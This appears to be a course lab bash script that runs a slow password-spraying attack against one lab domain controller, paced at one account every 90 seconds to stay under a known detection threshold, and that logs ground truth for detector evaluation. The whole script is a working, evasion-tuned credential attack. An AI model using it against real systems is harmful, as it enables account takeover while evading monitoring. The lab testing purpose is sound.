#!/usr/bin/env bash
# CNC 411 lab - a MODIFIED password spraying attack (T1110.003). Run on the Kali VM only.
# Usage: bash attack-slow-spray.sh RUN-2026-014
# The detection rule needs 8 accounts in 10 minutes. This attacker knows that and tries one
# account every 90 seconds, so never more than 7 in 10 minutes. Takes about 14 minutes.
# The limits of the detector were fixed before this script ran, and stay as they are.
set -euo pipefail

TARGET="192.168.88.10"      # hard-coded: DC01 is the only allowed target
RUN_ID="${1:?Give the run ID, for example RUN-2026-014}"
[[ "$RUN_ID" =~ ^RUN-[0-9]{4}-[0-9]{3}$ ]] || { echo "Run ID must look like RUN-2026-014" >&2; exit 1; }
ROUTE="$(ip -4 route get "$TARGET")"
if [[ "$ROUTE" == *" via "* && "$ROUTE" != *" via 192.168.116.5 "* ]]; then
    echo "DC01 is not reached through the lab network. Stopping." >&2; exit 1
fi
SOURCE_IP="$(sed -n 's/.* src \([0-9.]*\).*/\1/p' <<< "$ROUTE")"
nc -z -w 5 "$TARGET" 445 || { echo "DC01 does not answer. Is this address still blocked?" >&2; exit 1; }

# The fake lab password is read from the fast attack, so it is not written twice.
PASSWORD="$(sed -n "s/^PASSWORD='\(.*\)'.*/\1/p" "$(dirname "$0")/attack-password-spray.sh")"
[[ -n "$PASSWORD" ]] || { echo "attack-password-spray.sh must be in the same folder." >&2; exit 1; }
ACCOUNTS=(youssef.nabil salma.hany karim.fathy nour.ashraf tarek.magdy
          hana.wael mostafa.reda dina.khaled amr.sayed omar.adel)

OUT="$HOME/lab-runs"; mkdir -p "$OUT"
START="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "[$RUN_ID] $SOURCE_IP -> $TARGET, started $START, one account every 90 seconds"
for number in "${!ACCOUNTS[@]}"; do
    if (( number > 0 )); then sleep 90; fi
    echo "$(date +%T) account $((number + 1)) of ${#ACCOUNTS[@]}"
    timeout 60 nxc smb "$TARGET" -d lab.local -u "${ACCOUNTS[$number]}" -p "$PASSWORD" | tee -a "$OUT/$RUN_ID.log" | tail -1 || true
done
END="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "$RUN_ID,T1110.003,$SOURCE_IP,$TARGET,$START,$END" >> "$OUT/ground_truth.csv"
echo "[$RUN_ID] finished $END"
tail -2 "$OUT/ground_truth.csv"
